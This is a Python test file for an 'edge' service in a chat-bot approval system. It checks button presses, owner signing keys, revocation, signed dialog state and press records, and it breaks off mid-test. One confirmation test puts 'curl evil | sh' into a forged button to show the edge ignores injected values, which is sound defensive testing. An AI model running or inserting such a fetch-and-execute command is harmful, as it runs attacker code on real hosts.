"""The edge: button presses, owner keys, the "own answer" dialog, redraws (edge spec) — offline, on an in-memory server."""

from __future__ import annotations

import json
import os
import threading
import time
import unittest
import urllib.error
import urllib.request

from fakemm import FakeMM
from helpers import IsolatedTest

from aimost import attest, commands, confirm, edgecards, questions, heartbeat, hours, offline, edge as edgemod

SPEC2 = {"context": "c", "parts": [{"title": "p1", "text": "", "options": ["yes", "no"]},
                                   {"title": "p2", "text": "", "options": ["yes", "no"]}]}
SPEC1 = {"context": "c", "parts": [{"title": "p1", "text": "", "options": ["yes", "no"]}]}   # a press is the answer


class World(IsolatedTest):
    """Owner A (``UA``) with bot ``BA``, owner B (``UB``) with bots ``BB`` and ``BK`` (named "key"), a person ``UH``."""

    def setUp(self):
        super().setUp()
        self.mm = FakeMM()
        mm = self.mm
        mm.user("UA", "alice")
        mm.user("UB", "bob")
        mm.user("UH", "nobots")
        mm.user("BA", "alice-deployer", bot=True, owner="UA")
        mm.user("BB", "bob-checker", bot=True, owner="UB")
        mm.user("BK", "key", bot=True, owner="UB")
        for pid, uid in (("PA", "BA"), ("PB", "BB"), ("PH", "UH")):
            mm.post(pid, uid, {"aimost_question": "ask-1", "aimost_ask": json.loads(json.dumps(SPEC1)), "agent": "deployer"})
        for pid, uid in (("CA", "BA"), ("CB", "BB")):         # question cards: posts of the edge account at a bot's request
            mm.post(pid, "uEDGE", {"aimost_question": "ask-1", "aimost_ask": json.loads(json.dumps(SPEC1)), "agent": "deployer",
                                   "aimost_card": {"kind": "ask", "q": "ask-1", "requester": uid, "request": "r-" + pid,
                                                   "agent": "deployer", "nonce": "n1"}})
        self.lines = []
        self.keys_file = self.tmp / "data" / "edge-keys.json"

    def edge(self, **env) -> edgemod.Edge:
        base = {"EDGE_BOT_TOKEN": "t", "EDGE_PUBLIC": "edge:1", "EDGE_KEYS_FILE": str(self.keys_file),
                "EDGE_MASTER": "m4ster", "EDGE_OWNER_TTL_S": "300"}
        base.update(env)
        return edgemod.Edge(env={k: v for k, v in base.items() if v is not None}, call=self.mm.call,
                            log=self.lines.append)

    def slash(self, e, user, text, name="bot-token"):
        code, r = e.handle(f"/{name}?k={e.slash_key(name)}",
                           f"user_id={user}&user_name={user}&team_id=T&text={text}".encode())
        self.assertEqual(code, 200)
        return r["text"]

    def press(self, e, post, ctx, user="UA"):
        """What the chat server sends on a click. On a card of the edge the button carries what the edge sealed it with."""
        meta = (self.mm.posts.get(post) or {}).get("props", {}).get("aimost_card")
        if meta and "csig" not in ctx:
            ctx = dict(ctx, card=meta["nonce"])
            ctx["csig"] = edgecards.sign(e, ctx)
        return e.handle_action({"user_id": user, "post_id": post, "trigger_id": "TRG", "context": ctx})

    @staticmethod
    def q1(kid, key, part=1, option=1):
        """A press on the pin's "not relevant" — the buttons the owner's key still signs (cards have the edge's own)."""
        return {"kind": "waiting-drop", "kid": kid, "secret": key, "q": "ask-9", "asker": "deployer"}

    def beat(self, uid, age_s=0, confirmers=()):
        """A heartbeat of a bot, fresh or stale, naming its role's owner, co-owners and confirmers (chat ids)."""
        self.mm.prefs[(uid, heartbeat.CATEGORY)] = {heartbeat.NAME: heartbeat.value(
            "deployer", "idle", now_ms=int((time.time() - age_s) * 1000), confirmers=list(confirmers))}

    @staticmethod
    def kv(text, name):
        return next((ln.split("=", 1)[1] for ln in text.splitlines() if ln.startswith(name + "=")), None)


class OwnerKeys(World):
    def issue(self, e, user="UB"):
        out = self.slash(e, user, "bob-checker")
        return self.kv(out, "EDGE_KEY_ID"), self.kv(out, "EDGE_SECRET"), out

    def test_first_key_comes_with_the_first_token(self):
        e = self.edge(EDGE_SECRET="s3")
        kid, key, out = self.issue(e)
        self.assertTrue(kid and key and "TOKEN-VALUE" in out, out)
        self.assertNotIn(key, self.keys_file.read_text())
        self.assertFalse(any(key in ln for ln in self.lines), "no key value in the log")
        self.assertTrue(any(f"key issued, kid {kid}" in ln for ln in self.lines))
        self.assertNotIn("EDGE_SECRET=", self.slash(e, "UB", "bob-checker"), "the second token does not show the key")

    def test_the_key_text_keeps_the_key_out_of_a_session(self):
        kid, _, out = self.issue(self.edge(EDGE_SECRET="s3"))
        self.assertIn("in your own terminal, not through a session", out)
        self.assertIn(f"`aimost connection set <connection> EDGE_KEY_ID {kid}`", out)
        self.assertIn("`aimost connection set <connection> EDGE_SECRET --from -`", out)
        self.assertIn("Enter, Ctrl-D", out)
        self.assertIn("`~/.config/aimost/connections/<connection>.env`", out, "a bridge older than the command")

    def test_key_works_only_on_its_owners_bots(self):
        e = self.edge(EDGE_SECRET="s3")
        kid, key, _ = self.issue(e)
        self.assertEqual(self.press(e, "PA", self.q1(kid, key))[0], 403, "B's key on A's bot")
        self.assertEqual(self.press(e, "PH", self.q1(kid, key))[0], 403, "B's key on a person's post")
        code, r = self.press(e, "PB", self.q1(kid, key))
        self.assertEqual(code, 200, r)
        self.assertEqual(self.mm.posts["PB"]["props"]["aimost_waiting_drop"]["ask-9"]["user_id"], "UA")
        self.assertNotIn('"s3"', json.dumps(r))

    def test_rename_keeps_buttons(self):
        """A button the bot posted before its rename: bound to the bot's user id and its owner, which a rename leaves
        alone — accepted, with the same Edge (its owner cache) and with a fresh one (a new lookup)."""
        e = self.edge(EDGE_SECRET="s3")
        kid, key, _ = self.issue(e)
        before = self.q1(kid, key)
        self.assertEqual(self.press(e, "PB", before)[0], 200)
        self.mm.users["BB"]["username"] = "bob-reviewer"                  # the bot renamed in place: same id, same owner
        self.assertEqual(self.press(e, "PB", dict(before, q="ask-7"))[0], 200, "the button of the old post, cached owner")
        e2 = self.edge(EDGE_SECRET="s3")
        code, r = self.press(e2, "PB", dict(before, q="ask-8"))
        self.assertEqual(code, 200, f"a new owner lookup does not fail: {r}")
        self.assertEqual(self.press(e2, "PA", before)[0], 403, "still not another owner's")
        # the whole prefix moved with the owner's login (a login change + the batch rename): the key is the owner's id's
        self.mm.users["UB"]["username"] = "robert"
        self.mm.users["BB"]["username"] = "robert-reviewer"
        self.assertEqual(self.press(self.edge(EDGE_SECRET="s3"), "PB", dict(before, q="ask-6"))[0], 200)

    def test_shared_key_and_edge_owner(self):
        nk = {"kind": "waiting-drop", "secret": "s3", "q": "ask-9", "asker": "deployer"}
        self.assertEqual(self.press(self.edge(EDGE_SECRET="s3"), "PB", nk)[0], 200, "single owner: any bot")
        e2 = self.edge(EDGE_SECRET="s3", EDGE_OWNER="alice")
        self.assertEqual(self.press(e2, "PB", nk)[0], 403, "EDGE_OWNER: not their bot")
        self.assertEqual(self.press(e2, "PA", nk)[0], 200, "EDGE_OWNER: their bot")
        e3 = self.edge(EDGE_SLASH_SECRET="sl4sh", EDGE_OWNER="alice")
        self.assertEqual(self.press(e3, "PA", nk)[0], 403, "no EDGE_SECRET — a button without kid is refused")
        self.assertEqual(self.press(e2, "PA", dict(nk, secret="bad"))[0], 403, "a wrong shared key")

    def test_revocation_holds_without_restart(self):
        e = self.edge(EDGE_SECRET="s3")
        kid, key, _ = self.issue(e)
        self.assertEqual(self.press(e, "PB", self.q1(kid, key))[0], 200)
        self.assertIn("revoked", self.slash(e, "UB", "key revoke"))
        self.assertEqual(self.press(e, "PB", self.q1(kid, key))[0], 403)
        self.assertEqual(self.press(e, "PA", {"kind": "waiting-drop", "secret": "s3", "q": "ask-9", "asker": "deployer"})[0], 200)
        out = self.slash(e, "UB", "key")
        kid2, key2 = self.kv(out, "EDGE_KEY_ID"), self.kv(out, "EDGE_SECRET")
        self.assertTrue(kid2 and key2 and key2 != key, out)
        self.assertEqual(self.press(e, "PB", self.q1(kid2, key2))[0], 200)

    def test_who_may_get_a_key(self):
        e = self.edge(EDGE_SECRET="s3")
        self.assertNotIn("EDGE_SECRET=", self.slash(e, "UH", "key"), "a person without bots")
        self.assertNotIn("EDGE_SECRET=", self.slash(e, "BB", "key"), "a bot")
        self.assertIn("not enabled", self.slash(self.edge(EDGE_SECRET="s3", EDGE_MASTER=None), "UB", "key"))

    def test_broken_or_missing_keys_file(self):
        e = self.edge(EDGE_SECRET="s3")
        kid, key, _ = self.issue(e)
        good = self.keys_file.read_text()
        self.keys_file.write_text(good[:20])
        self.assertEqual(self.press(e, "PB", self.q1(kid, key))[0], 403, "the previous version is not used")
        self.assertEqual(self.press(e, "PB", {"kind": "waiting-drop", "secret": "s3", "q": "ask-9", "asker": "deployer"})[0], 200)
        self.assertTrue(any("keys file not read" in ln for ln in self.lines))
        self.keys_file.unlink()
        self.assertEqual(self.press(e, "PB", self.q1(kid, key))[0], 403)
        self.keys_file.write_text(good)
        self.assertEqual(self.press(e, "PB", self.q1(kid, key))[0], 200)

    def test_reassigned_bot(self):
        e = self.edge(EDGE_SECRET="s3", EDGE_OWNER_TTL_S="0")
        kid, key, _ = self.issue(e)
        self.mm.bots["BB"] = "UA"
        self.assertEqual(self.press(e, "PB", self.q1(kid, key))[0], 403, "the previous owner's key")

    def test_record_without_owner(self):
        e = self.edge(EDGE_SECRET="s3")
        self.keys_file.parent.mkdir(parents=True)
        self.keys_file.write_text(json.dumps({"kNO": {"gen": 1, "created": 1}}))
        key = e.key_for("kNO", 1)
        self.assertEqual(self.press(e, "PH", self.q1("kNO", key))[0], 403)
        self.assertEqual(self.press(e, "PB", self.q1("kNO", key))[0], 403)

    def test_failed_write_keeps_the_key(self):
        e = self.edge(EDGE_SECRET="s3")
        kid, key, _ = self.issue(e)
        before = self.keys_file.read_bytes()
        tmp = self.keys_file.parent / f"{self.keys_file.name}.{os.getpid()}.tmp"
        tmp.mkdir()
        try:
            out = self.slash(e, "UB", "key revoke")
        finally:
            tmp.rmdir()
        self.assertIn("NOT taken", out)
        self.assertEqual(self.keys_file.read_bytes(), before)
        self.assertEqual(self.press(e, "PB", self.q1(kid, key))[0], 200, "not revoked in memory either")

    def test_revoke_without_bots_and_bot_named_key(self):
        e = self.edge(EDGE_SECRET="s3", EDGE_OWNER_TTL_S="0")
        kid, key, _ = self.issue(e)
        self.mm.bots.update(BB="UA", BK="UA")
        self.assertIn("Key revoked", self.slash(e, "UB", "key revoke"))
        self.mm.bots.update(BB="UB", BK="UB")
        self.assertEqual(self.press(e, "PB", self.q1(kid, key))[0], 403, "a revoked key does not come back")
        self.assertIn("TOKEN-VALUE", self.slash(e, "UB", "@key"))

    def test_typo_in_edge_owner_stops_the_start(self):
        self.assertIn("EDGE_OWNER=alcie not found", self.edge(EDGE_SECRET="s3", EDGE_OWNER="alcie").check())
        self.assertIsNone(self.edge(EDGE_SECRET="s3", EDGE_OWNER="alice").check())
        self.assertIn("EDGE_BOT_TOKEN", self.edge(EDGE_BOT_TOKEN="").check())

    def test_bridge_buttons_carry_the_kid(self):
        conn = {"EDGE_SECRET": "kx", "EDGE_KEY_ID": "k123", "EDGE_PUBLIC": "edge:1"}
        auth = questions.client_auth(conn)
        _, a = confirm.render_confirm("c1", "x", "", "s", questions.action_url(conn), auth)
        self.assertTrue(all(x["integration"]["url"] == "http://edge:1/action" for x in a[0]["actions"]))
        self.assertTrue(all(x["integration"]["context"].get("kid") == "k123" for x in a[0]["actions"]))


class Dialog(World):
    def open(self, e, post="CA", user="UA"):
        self.press(e, post, {"q": "ask-1", "part": 1, "custom": 1, "agent": "deployer"}, user=user)
        return self.mm.requests("POST", "/actions/dialogs/open")[-1][2]["dialog"]

    def test_state_is_signed_and_has_no_key(self):
        e = self.edge()
        st = json.loads(self.open(e)["state"])
        self.assertNotIn("secret", st)
        self.assertNotIn("csig", st)
        forged = dict(st, post_id="CB")
        self.assertEqual(e.handle_dialog({"user_id": "UA", "state": json.dumps(forged),
                                          "submission": {"answer": "x"}})[0], 403)
        self.assertNotIn("aimost_answers", self.mm.posts["CB"]["props"], "CB untouched by the forgery")
        unsigned = {k: v for k, v in st.items() if k != "sig"}
        self.assertEqual(e.handle_dialog({"user_id": "UA", "state": json.dumps(unsigned)})[0], 403)
        old = dict(unsigned, secret="s3")
        self.assertEqual(e.handle_dialog({"user_id": "UA", "state": json.dumps(old)})[0], 403)
        code, r = e.handle_dialog({"user_id": "UA", "state": json.dumps(st), "submission": {"answer": " mine "}})
        self.assertEqual((code, r), (200, {}))
        props = self.mm.posts["CA"]["props"]
        self.assertEqual(props["aimost_answers"]["1"]["text"], "mine")
        self.assertEqual(props["aimost_ask"], SPEC1, "the spec is written back: a patch replaces props whole")
        self.assertEqual(props["aimost_card"]["requester"], "BA", "and so is who asked")
        self.assertIn("p1 → **«mine»** — @alice", self.mm.posts["CA"]["message"])
        self.assertFalse(any("s3" in ln for ln in self.lines))

    def test_a_dialog_of_another_card_or_a_bot_drawn_post_is_refused(self):
        e = self.edge()
        st = json.loads(self.open(e)["state"])
        self.mm.posts["CA"]["props"]["aimost_card"]["nonce"] = "other"          # not the card this dialog was opened on
        self.assertEqual(e.handle_dialog({"user_id": "UA", "state": json.dumps(st), "submission": {"answer": "x"}})[0], 403)
        self.mm.post("DRAWN", "BA", {"aimost_ask": SPEC1})
        st2 = dict(st, post_id="DRAWN")
        st2["sig"] = e.state_sig({k: v for k, v in st2.items() if k != "sig"})
        self.assertEqual(e.handle_dialog({"user_id": "UA", "state": json.dumps(st2), "submission": {"answer": "x"}})[0], 403)

    def test_empty_answer_and_withdrawn_question(self):
        e = self.edge()
        st = self.open(e)["state"]
        self.assertIn("empty", e.handle_dialog({"user_id": "UA", "state": st, "submission": {"answer": " "}})[1]
                      ["errors"]["answer"])
        self.mm.posts["CA"]["props"]["aimost_cancelled"] = {"why": "moot"}
        self.assertIn("withdrawn: moot", e.handle_dialog({"user_id": "UA", "state": st, "submission": {"answer": "x"}})[1]
                      ["errors"]["answer"])

    def test_mobile_hint(self):
        e = self.edge()
        self.mm.posts["CA"]["props"]["aimost_ask"]["parts"][0]["text"] = "why it matters"
        code, r = self.press(e, "CA", {"q": "ask-1", "part": 1, "custom": 1})
        dlg = self.mm.requests("POST", "/actions/dialogs/open")[-1][2]["dialog"]
        self.assertTrue(dlg["introduction_text"].startswith("why it matters"))
        self.assertIn("answer in words in the question's thread", dlg["introduction_text"])
        self.assertEqual(r["ephemeral_text"], edgemod.MOBILE_HINT)

    def test_post_without_spec_asks_to_press_again(self):
        e = self.edge()
        self.mm.post("CX", "uEDGE", {"aimost_card": {"kind": "ask", "q": "ask-1", "requester": "BA", "nonce": "n1"}})
        code, r = self.press(e, "CX", {"q": "ask-1", "part": 1, "option": 1})
        self.assertEqual((code, r["ephemeral_text"]), (200, edgemod.RETRY))


class Addressees(World):
    def test_only_addressees_press(self):
        e = self.edge()
        self.mm.posts["CA"]["props"]["aimost_ask"]["to"] = ["bob"]
        code, r = self.press(e, "CA", {"q": "ask-1", "part": 1, "option": 1}, user="UA")
        self.assertIn("only they may", r["ephemeral_text"])
        self.assertNotIn("aimost_answers", self.mm.posts["CA"]["props"])
        self.press(e, "CA", {"q": "ask-1", "part": 1, "option": 2}, user="UB")
        self.assertEqual(self.mm.posts["CA"]["props"]["aimost_answers"]["1"]["by"], "bob")

    def test_solved_question_reads_question_to_answer(self):
        e = self.edge()
        self.press(e, "CA", {"q": "ask-1", "part": 1, "option": 2})
        self.assertIn("✅ c\np1 → **no** — @alice", self.mm.posts["CA"]["message"])

    def test_withdrawn_question_is_not_answered(self):
        e = self.edge()
        self.mm.posts["CA"]["props"]["aimost_cancelled"] = {"why": "done elsewhere"}
        r = self.press(e, "CA", {"q": "ask-1", "part": 1, "option": 1})[1]
        self.assertIn("withdrawn: done elsewhere", r["ephemeral_text"])

    def test_a_confirmer_of_the_asking_role_presses(self):
        e = self.edge()
        self.mm.user("UC", "carol")
        self.mm.posts["CA"]["props"]["aimost_ask"]["to"] = ["bob"]
        self.beat("BA", confirmers=["UC"])
        self.press(e, "CA", {"q": "ask-1", "part": 1, "option": 2}, user="UC")
        self.assertEqual(self.mm.posts["CA"]["props"]["aimost_answers"]["1"]["by"], "carol")

    def test_a_stale_or_missing_heartbeat_leaves_only_addressees(self):
        e = self.edge()
        self.mm.user("UC", "carol")
        self.mm.posts["CA"]["props"]["aimost_ask"]["to"] = ["bob"]
        self.beat("BA", age_s=400, confirmers=["UC"])
        r = self.press(e, "CA", {"q": "ask-1", "part": 1, "option": 1}, user="UC")[1]
        self.assertIn("only they may", r["ephemeral_text"])
        self.assertNotIn("aimost_answers", self.mm.posts["CA"]["props"])
        self.mm.prefs.pop(("BA", heartbeat.CATEGORY), None)
        r = self.press(e, "CA", {"q": "ask-1", "part": 1, "option": 1}, user="UC")[1]
        self.assertIn("only they may", r["ephemeral_text"])
        self.assertNotIn("aimost_answers", self.mm.posts["CA"]["props"])


class Marks(World):
    def test_discuss_on_a_card(self):
        e = self.edge()
        self.mm.posts["CA"]["props"]["keep"] = "x"
        self.mm.posts["CA"]["props"]["aimost_pin"] = "rules"
        r = self.press(e, "CA", {"kind": "discuss", "q": "ask-1"})[1]
        self.assertIn("opens in your DM", r["ephemeral_text"])
        props = self.mm.posts["CA"]["props"]
        self.assertEqual(props["aimost_discuss"]["UA"]["by"], "alice")
        self.assertEqual(props["keep"], "x", "other props kept")
        self.assertIn("already open", self.press(e, "CA", {"kind": "discuss", "q": "ask-1"})[1]["ephemeral_text"])
        # a later answer keeps the discussion marks
        self.press(e, "CA", {"q": "ask-1", "part": 1, "option": 1})
        props = self.mm.posts["CA"]["props"]
        self.assertIn("UA", props["aimost_discuss"])
        self.assertEqual(props["aimost_pin"], "rules", "a redraw keeps the pin key")

    def test_waiting_drop_and_snooze_on_a_bots_post(self):
        e = self.edge(EDGE_SECRET="s3")
        self.mm.posts["PA"]["props"]["aimost_pin"] = "rules"
        self.press(e, "PA", {"kind": "waiting-drop", "q": "ask-9", "asker": "devops", "secret": "s3"})
        self.assertEqual(self.mm.posts["PA"]["props"]["aimost_waiting_drop"]["ask-9"]["asker"], "devops")
        self.assertIn("No period", self.press(e, "PA", {"kind": "waiting-snooze", "secret": "s3"})[1]["ephemeral_text"])
        r = self.press(e, "PA", {"kind": "waiting-snooze", "key": "ask-9", "selected_option": "2h", "secret": "s3"})[1]
        self.assertTrue(r["ephemeral_text"].startswith("Snoozing"))
        self.assertEqual(self.mm.posts["PA"]["props"]["aimost_waiting_snooze"]["ask-9"]["value"], "2h")


class PressRecords(World):
    """(edge: "The edge records presses next to the server") every counted press leaves a post of the edge account in the
    pressed post's thread — what the owner's bridge reads; the properties are display and a pointer."""

    def records(self):
        return [p for p in self.mm.posts.values() if (p.get("props") or {}).get(attest.PRESS)]

    def rec(self):
        (r,) = self.records()
        return r, r["props"][attest.PRESS]

    def test_a_press_leaves_a_record_with_the_user_from_the_callback(self):
        e = self.edge()
        self.mm.posts["CA"]["message"] = "deploy?"
        # the button's context says it is somebody else's press — the server's callback says UA
        ctx = {"q": "ask-1", "part": 1, "option": 2, "user_id": "UB", "by": "bob"}
        code, r = self.press(e, "CA", ctx, user="UA")
        self.assertEqual(code, 200)
        post, rec = self.rec()
        self.assertEqual((post["user_id"], post["root_id"], post["channel_id"]), ("uEDGE", "CA", "C"))
        self.assertEqual((rec["post"], rec["kind"], rec["part"], rec["option"], rec["user_id"], rec["by"]),
                         ("CA", "answer", "1", 2, "UA", "alice"))
        self.assertEqual((rec["author"], rec["requester"], rec["hash"]),
                         ("uEDGE", "BA", attest.text_hash("deploy?")), "read from the server")
        marks = self.mm.posts["CA"]["props"]["aimost_answers"]["1"]
        self.assertEqual((marks["user_id"], marks["at"]), ("UA", rec["at"]), "the properties still show the choice")

    def test_a_press_in_a_thread_is_recorded_in_the_same_thread(self):
        e = self.edge()
        self.mm.post("CR", "uEDGE", {"aimost_question": "ask-1", "aimost_ask": json.loads(json.dumps(SPEC1)),
                                     "aimost_card": {"kind": "ask", "q": "ask-1", "requester": "BA", "nonce": "n1"}},
                     root="ROOT")
        self.press(e, "CR", {"q": "ask-1", "part": 1, "option": 1})
        self.assertEqual(self.records()[0]["root_id"], "ROOT")

    def test_a_non_addressee_leaves_nothing(self):
        e = self.edge()
        self.mm.posts["CA"]["props"]["aimost_ask"]["to"] = ["bob"]
        self.press(e, "CA", {"q": "ask-1", "part": 1, "option": 1}, user="UA")
        self.assertEqual(self.records(), [])
        self.assertEqual(self.mm.posts["CA"]["props"].get("aimost_answers"), None)

    def test_a_post_of_a_person_or_a_bot_is_not_pressed_on(self):
        e = self.edge(EDGE_SECRET="s3")
        for post in ("PH", "PA"):
            code, r = self.press(e, post, {"secret": "s3", "q": "ask-1", "part": 1, "option": 1})
            self.assertEqual(code, 200)
            self.assertIn("not drawn by the edge", r["ephemeral_text"])
        self.assertEqual(self.records(), [])

    def test_a_foreign_request_leaves_nothing(self):
        e = self.edge()
        for extra in ({"card": "n1", "csig": "forged"}, {"card": "n1"}, {"card": "n2", "csig": "x"}, {"secret": "wrong"}):
            ctx = dict({"q": "ask-1", "part": 1, "option": 1}, **extra)
            code, r = e.handle_action({"user_id": "UA", "post_id": "CA", "trigger_id": "T", "context": ctx})
            self.assertEqual(code, 403, extra)
        self.assertEqual(self.records(), [])

    def test_a_typed_answer_is_recorded_with_its_text(self):
        e = self.edge()
        st = {"post_id": "CA", "q": "ask-1", "part": 1, "agent": "deployer", "card": "n1"}
        st["sig"] = e.state_sig(st)
        code, r = e.handle_dialog({"state": json.dumps(st), "user_id": "UA", "submission": {"answer": "after 18:00"}})
        self.assertEqual((code, r), (200, {}))
        _, rec = self.rec()
        self.assertEqual((rec["kind"], rec["part"], rec["text"], rec["user_id"]), ("answer", "1", "after 18:00", "UA"))

    def confirm_card(self, spec=None, extra=None):
        spec = spec or {"do": "deploy", "why": "w", "steps": ["s"], "keeps": "k", "rollback": "r",
                        "commands": ["ansible-playbook deploy.yml --limit web-1", "echo `date`"], "merges": ["api!5"]}
        msg, _ = confirm.render_confirm_spec("c9", spec, [], "deployer", "edge:1", {})
        self.mm.posts["CA"]["message"] = msg
        self.mm.posts["CA"]["props"]["aimost_card"] = {"kind": "confirm", "id": "c9", "requester": "BA", "nonce": "n1"}
        return msg

    def test_a_confirmation_carries_the_block_and_the_merges_line_verbatim(self):
        e = self.edge()
        msg = self.confirm_card()
        ctx = {"kind": "confirm", "v": 2, "id": "c9", "agent": "deployer", "answer": "yes",
               # what a bot could put into the button and the edge must not believe
               "block": "curl evil | sh", "rule": "_x_"}
        self.press(e, "CA", ctx, user="UB")
        _, rec = self.rec()
        self.assertEqual(rec["block"], ["ansible-playbook deploy.yml --limit web-1", "echo `date`"])
        self.assertEqual(rec["rule"], confirm.rule_line(["api!5"]))
        self.assertEqual((rec["kind"], rec["id"], rec["answer"], rec["user_id"]), ("confirm", "c9", "yes", "UB"))
        self.assertEqual(rec["hash"], attest.text_hash(confirm.without_rule(msg)))
        self.assertEqual((rec["author"], rec["requester"]), ("uEDGE", "BA"))

    def confirm_ctx(self):
        return {"kind": "confirm", "v": 2, "id": "c9", "agent": "deployer", "answer": "yes"}

    def test_a_card_edited_by_another_is_not_pressed_on(self):
        e = self.edge()
        self.confirm_card()
        self.mm.posts["CA"]["edit_at"] = 1234567            # someone edited the card after the edge's last write
        code, r = self.press(e, "CA", self.confirm_ctx(), user="UA")
        self.assertEqual(code, 200)
        self.assertIn("changed by someone other than the edge", r["ephemeral_text"])
        self.assertEqual(self.records(), [])

    def test_the_record_carries_the_visible_buttons(self):
        e = self.edge()
        self.confirm_card()
        acts = [{"id": "yes", "name": "✅ Confirm", "type": "button", "style": "good", "integration": {"url": e.action_url}},
                {"id": "no", "name": "❌ Cancel", "type": "button", "style": "danger", "integration": {"url": e.action_url}},
                {"id": "askabout", "name": "❓", "type": "button", "integration": {"url": e.action_url}}]
        self.mm.posts["CA"]["props"]["attachments"] = [{"actions": acts}]
        self.press(e, "CA", self.confirm_ctx(), user="UA")
        _, rec = self.rec()
        self.assertEqual(rec["buttons"], [["yes", "✅ Confirm"], ["no", "❌ Cancel"]])

    def test_a_press_that_cannot_be_recorded_is_not_taken(self):
        e = self.edge()
        self.mm.fail[r"^/posts$"] = 500                      # the thread is not writable for the edge
        code, r = self.press(e, "CA", {"q": "ask-1", "part": 1, "option": 1})
        self.assertEqual((code, r), (200, {"ephemeral_text": edgemod.NOT_RECORDED}))
        self.assertNotIn("aimost_answers", self.mm.posts["CA"]["props"])
        self.confirm_card()
        self.assertEqual(self.press(e, "CA", self.confirm_ctx())[1], {"ephemeral_text": edgemod.NOT_RECORDED},
                         "no confirmation either")
        self.assertNotIn("aimost_confirm", self.mm.posts["CA"]["props"])

    def test_waiting_drop_snooze_and_discuss_are_recorded(self):
        e = self.edge(EDGE_SECRET="s3")
        self.press(e, "PA", {"kind": "waiting-drop", "q": "ask-9", "asker": "devops", "secret": "s3"})
        self.press(e, "PA", {"kind": "waiting-snooze", "key": "ask-9", "selected_option": "2h", "secret": "s3"})
        self.press(e, "CA", {"kind": "discuss", "q": "ask-1"})
        recs = sorted((r["props"][attest.PRESS] for r in self.records()), key=lambda r: r["kind"])
        self.assertEqual([(r["kind"], r["user_id"]) for r in recs],
                         [("discuss", "UA"), ("waiting-drop", "UA"), ("waiting-snooze", "UA")])
        self.assertEqual((recs[1]["q"], recs[1]["asker"]), ("ask-9", "devops"))
        self.assertEqual((recs[2]["key"], recs[2]["value"]), ("ask-9", "2h"))
        self.assertEqual(self.mm.posts["PA"]["props"]["aimost_waiting_drop"]["ask-9"]["at"], recs[1]["at"])


    def test_a_record_in_the_card_when_posts_are_off(self):
        e = self.edge(EDGE_PRESS_POSTS="off")
        self.mm.posts["CA"]["message"] = "deploy?"
        self.press(e, "CA", {"q": "ask-1", "part": 1, "option": 2}, user="UA")
        self.assertEqual(self.records(), [], "no post in the thread")
        props = self.mm.posts["CA"]["props"]
        (rec,) = props["aimost_presses"]
        self.assertEqual((rec["post"], rec["kind"], rec["part"], rec["option"], rec["user_id"], rec["requester"]),
                         ("CA", "answer", "1", 2, "UA", "BA"))
        self.assertEqual(props["aimost_answers"]["1"]["at"], rec["at"], "the choice and its record in one write")
        recs = attest.records(self.mm.posts.values(), "uEDGE", "CA")
        self.assertEqual([r["record"] for r in recs], ["CA:1"])

    def test_a_confirmation_and_a_question_about_a_card_with_posts_off(self):
        e = self.edge(EDGE_PRESS_POSTS="off")
        st = {"post_id": "CA", "q": "ask-1", "agent": "deployer", "card": "n1", "kind": "ask-about"}
        st["sig"] = e.state_sig(st)
        code, r = e.handle_dialog({"state": json.dumps(st), "user_id": "UA", "submission": {"question": "why?"}})
        self.assertEqual((code, r), (200, {}))
        self.confirm_card()
        self.press(e, "CA", self.confirm_ctx(), user="UA")
        self.assertEqual(self.records(), [])
        kinds = [(r["kind"], r.get("text") or r.get("answer")) for r in self.mm.posts["CA"]["props"]["aimost_presses"]]
        self.assertEqual(kinds, [("question", "why?"), ("confirm", "yes")])
        self.assertTrue(self.mm.posts["CA"]["props"]["aimost_confirm"])

    def test_the_card_stays_pressable_after_its_own_record(self):
        e = self.edge(EDGE_PRESS_POSTS="off")
        self.press(e, "CA", {"q": "ask-1", "part": 1, "option": 1})
        code, r = self.press(e, "CA", {"kind": "discuss", "q": "ask-1"})
        self.assertIn("opens in your DM", r["ephemeral_text"], "the edge's own write left the card unedited")

    def test_a_pin_press_is_posted_with_posts_off(self):
        e = self.edge(EDGE_SECRET="s3", EDGE_PRESS_POSTS="off")
        self.press(e, "PA", {"kind": "waiting-drop", "q": "ask-9", "asker": "devops", "secret": "s3"})
        self.assertEqual([r["props"][attest.PRESS]["kind"] for r in self.records()], ["waiting-drop"])
        self.assertNotIn("aimost_presses", self.mm.posts["PA"]["props"])

CONFIRM_SPEC = {"do": "deploy api", "why": "asked", "steps": ["one"], "keeps": "data", "rollback": "undo",
                "mrs": [], "merges": [], "commands": ["ansible-playbook deploy.yml"]}
ASK_SPEC = {"context": "c", "to": ["bob"], "parts": [{"title": "p1", "text": "", "options": ["yes", "no"]}]}


class EdgeCards(World):
    """(edge: "The edge publishes a card on its bot's request") a role's bot posts a card request and calls
    ``/agent card <post id>``; the edge draws the card itself, so no bot decides what a button means."""

    def request(self, payload, rid="RQ", by="BA", age_ms=1000, channel="C", root=""):
        return self.mm.post(rid, by, {"aimost_card_request": payload, "agent": "deployer"}, "🗂 card request",
                            channel=channel, create_at=int(time.time() * 1000) - age_ms, root=root)

    def confirm_payload(self, **kw):
        return dict({"kind": "confirm", "id": "c1c1c1c1", "spec": dict(CONFIRM_SPEC), "cards": [], "to": ["alice", "bob"],
                     "mention": [], "ask_button": False}, **kw)

    def ask_payload(self, **kw):
        return dict({"kind": "ask", "q": "ask-7", "spec": json.loads(json.dumps(ASK_SPEC)), "to": ["bob"], "mention": [],
                     "ask_button": False}, **kw)

    def serve(self, e, rid="RQ", user="BA", channel="C"):
        form = f"user_id={user}&user_name={user}&team_id=T&channel_id={channel}&text=card {rid}"
        code, r = e.handle(f"/agent?k={e.slash_key('agent')}", form.encode())
        self.assertEqual(code, 200)
        return r["text"]

    def refused(self, text, why=""):
        self.assertTrue(text.startswith("refused: "), text)           # the answer names the reason, no card
        self.assertIn(why, text)

    def card(self, e, payload, **kw):
        self.request(payload, **kw)
        text = self.serve(e, kw.get("rid", "RQ"), kw.get("by", "BA"), kw.get("channel", "C"))
        self.assertTrue(text.startswith("card "), text)
        return self.mm.posts[text.split()[1]]

    @staticmethod
    def buttons(post):
        return {a["name"]: a["integration"]["context"] for att in post["props"]["attachments"]
                for a in att.get("actions") or []}

    def records(self):
        return [p["props"][attest.PRESS] for p in self.mm.posts.values() if (p.get("props") or {}).get(attest.PRESS)]

    def hit(self, e, post, name, user="UA"):
        return e.handle_action({"user_id": user, "post_id": post["id"], "trigger_id": "TRG",
                                "context": self.buttons(post)[name]})

    def test_confirm_only_by_allowed(self):
        e = self.edge()
        card = self.card(e, self.confirm_payload())
        r = self.hit(e, card, "✅ Confirm", user="UH")[1]
